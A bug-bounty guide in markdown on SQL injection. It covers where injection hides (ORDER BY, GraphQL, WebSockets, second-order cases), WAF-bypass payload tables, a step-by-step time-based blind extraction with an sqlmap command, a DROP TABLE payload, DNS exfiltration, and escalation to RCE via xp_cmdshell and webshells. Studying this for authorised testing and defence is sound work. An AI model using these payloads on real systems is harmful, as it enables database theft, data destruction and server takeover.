# 💉 SQLi — SQL Injection

Not dead — just hiding in places scanners don't look. ORDER BY, GraphQL, WebSockets, and second-order contexts are the new frontier.
Pays $1,000–$15,000. Read-only = medium. Write/RCE via stacked queries or OOB exfil = critical.

## Triggers — What to Look For

- **Sorting/ordering parameters**: `?sort=name&dir=ASC` — ORDER BY injection is rarely parameterized
- **GraphQL arguments**: Enum-type arguments or filters that pass directly to SQL without parameterization
- **Search/filter features**: Full-text search, date range filters, multi-column filters with complex WHERE clauses
- **Import/bulk operations**: CSV upload, bulk update, or batch API endpoints that construct dynamic SQL
- **Second-order contexts**: Data stored safely but used unsanitized in a later query (username in audit log queries, filename in reports)
- **Error messages**: Stack traces revealing SQL dialects, ORM names, or query fragments in 500 responses

## Mind Training — Patterns from Real Bugs

1. **"ORDER BY is the last unparameterized clause in most ORMs"**
   → Perfex CRM CVE (2023): The sorting parameter was injected directly into the ORDER BY clause. ORMs parameterize WHERE but leave ORDER BY as string concatenation. Injected a CASE WHEN conditional to extract data boolean-style.

2. **"CTE (WITH clause) bypasses WAFs that only inspect SELECT/UNION patterns"**
   → gh0stfqce (2024), Private Program: WAF blocked UNION SELECT but not WITH...AS. Used `); WITH cte AS (SELECT password FROM users) SELECT * FROM cte--` to bypass the WAF and extract credentials.

3. **"When you can't see the response, make the database call home"**
   → NullSecurityX (2022), $3,000: Blind SQLi with no visible output. Used `xp_dirtree` on MSSQL to trigger a DNS lookup to attacker-controlled domain, exfiltrating data character-by-character in subdomain labels.

4. **"GraphQL over WebSocket skips the WAF entirely"**
   → Ahmed Ghadban (2023), $2,000: The HTTP GraphQL endpoint was behind a WAF. The same resolvers were available over WebSocket transport with no WAF inspection. Standard SQLi payloads worked unimpeded via the WS connection.

5. **"Second-order SQLi: safe on insert, deadly on retrieval"**
   → Omar Elshopky (2022), Private Program, RCE: Username stored with proper escaping. But an admin report feature concatenated stored usernames into a dynamic query. Registered with a crafted username containing stacked queries — triggered RCE when admin generated the report.

6. **"AI found what humans missed — LLMs are discovering real SQLi now"**
   → Claude discovered CVE-2026-26980, Ghost CMS, CVSS 9.4: An AI code review flagged a newsletter search endpoint where user input reached a raw SQL query through three layers of function calls. Human reviewers missed it because the taint path crossed module boundaries.

7. **"Dollar-quoting in PostgreSQL bypasses single-quote filtering"**
   → Security Research (2023): Input filtering stripped single quotes. PostgreSQL's dollar-quoting syntax `$$string$$` or `$tag$string$tag$` provides string delimiters without single quotes. Bypassed the filter entirely.

8. **"String splitting defeats character-length limits on injection"**
   → CTF/Real-world hybrid (2022): Input limited to 20 characters per field. Split the payload across multiple parameters that were concatenated server-side: `param1='; DROP TABLE u&param2=sers;--` reconstructed into a complete payload.

9. **"WAF comment fragmentation — inline comments break signature matching"**
   → Multiple Programs (2021–2024): WAF signature matches `UNION SELECT`. Breaking it as `UN/**/ION/**/SEL/**/ECT` or `UNION%0aSELECT` bypasses pattern matching while MySQL/PostgreSQL ignores the comments.

10. **"Numeric filter params seem safe but CASE WHEN makes them boolean oracles"**
    → Multiple Programs (2022): Parameters like `?min_price=100` appear numeric-only. But injecting `100 AND (CASE WHEN (SELECT substring(password,1,1) FROM users LIMIT 1)='a' THEN 1 ELSE 1/0 END)` creates a conditional error oracle.


## If You See X -> Test for Y Patterns

| If you see... | Test for... | Real report reference |
|:---|:---|:---|
| Sort parameter: `?sort=name&dir=ASC` | ORDER BY injection with CASE WHEN | Perfex CRM CVE (2023) |
| GraphQL endpoint | SQLi in resolver arguments (filters) | Ahmed Ghadban (2023), $2,000 |
| WebSocket transport | SQLi payloads over WS (bypass HTTP WAF) | Ahmed Ghadban (2023) |
| Search/filter feature | Blind SQLi in LIKE clause | Multiple programs |
| CSV import feature | Second-order SQLi via stored data | Omar Elshopky (2022), RCE |
| Error message with SQL syntax | Confirmed injectable parameter | Multiple programs |
| Login form | ' OR '1'='1 authentication bypass | Classic, still works on legacy |
| Forgot password / email field | Time-based blind SQLi | Multiple programs |

## Real-World Attack Flow: Blind SQLi to Data Exfil

```
Step 1: Confirm injection with timing
Request:  GET /api/users?sort=name&dir=ASC;WAITFOR+DELAY+'0:0:5'--
Response: Takes 5 seconds -> time-based blind SQLi confirmed

Step 2: Extract data char by char via oracle
Request:  GET /api/users?sort=(CASE+WHEN+SUBSTRING((SELECT+name+FROM+syslogins+WHERE+name='sa'),1,1)='s'+THEN+name+ELSE+SLEEP(5)+END)&dir=ASC
Delay = first char is 's', no delay = not 's'

Step 3: Full credential extraction
Automate with sqlmap: sqlmap -u "https://target.com/api/users?sort=name&dir=ASC" --technique=T --time-sec 5
```

## Bypass Techniques

| Technique | Payload | Why it works |
|:---|:---|:---|
| Inline comment fragmentation | `UN/**/ION/**/SEL/**/ECT` | MySQL ignores comments, breaks WAF signature |
| CTE (WITH clause) | `;WITH cte AS(SELECT password FROM users) SELECT * FROM cte--` | WAFs block UNION SELECT, not WITH |
| Dollar-quoting (PostgreSQL) | `$$admin$$` instead of `'admin'` | Bypasses single-quote filters |
| Hex encoding | `0x61646d696e` instead of `'admin'` | No quotes needed |
| Double URL encoding | `%2527` instead of `'` | WAF decodes once, app decodes twice |
| HTTP Parameter Pollution | `?id=1&id='+OR+1=1--` | WAF checks first (clean), app uses second |
| Unicode normalization | `%ef%bc%87` (fullwidth quote) instead of `'` | DB normalizes, WAF doesn't |
| Scientific notation | `1e0` instead of `1` in `1=1` | `1e0=1e0` bypasses `1=1` pattern |

## Validation Checklist

- [ ] **Confirm injection**: Show a verifiable difference — time delay, error message, DNS callback, or data extraction
- [ ] **Not a false positive**: Demonstrate the injected SQL actually executes (not just reflected in error text)
- [ ] **Data access proof**: Extract at least one row of sensitive data (username, email, hash) or demonstrate write capability
- [ ] **Authentication context**: Document whether injection requires authentication and what privilege level
- [ ] **Stacked queries test**: Check if `;` allows stacked queries — if yes, demonstrate write/RCE potential

## Escalation Paths

- **Boolean blind → Time-based → OOB exfil**: If boolean blind is too slow, switch to `SLEEP()` timing. If WAF blocks timing, use OOB via DNS (`load_file`, `xp_dirtree`, `UTL_HTTP`)
- **Read-only SQLi → RCE**: Stacked queries + `xp_cmdshell` (MSSQL), `COPY TO PROGRAM` (PostgreSQL), or `INTO OUTFILE` (MySQL webshell) = RCE
- **SQLi → Full DB dump**: Enumerate `information_schema.tables`, extract all sensitive tables. "One column" → "entire database" jumps severity
- **Low-priv SQLi → Admin creds**: Extract admin password hashes, API keys, or OAuth secrets from the database
- **Second-order → Supply chain**: If stored payloads trigger in admin/reporting contexts, demonstrate cross-privilege execution

## NEXT — Related Classes for Chaining

- **→ [02-ssrf.md](02-ssrf.md)**: SSRF to internal database admin panels can chain into authenticated SQLi with elevated privileges
- **→ [05-ato.md](05-ato.md)**: SQLi → extract password hashes or reset tokens → ATO at scale
- **→ [07-race-conditions.md](07-race-conditions.md)**: Race conditions in batch SQL operations can cause double-spend or data corruption
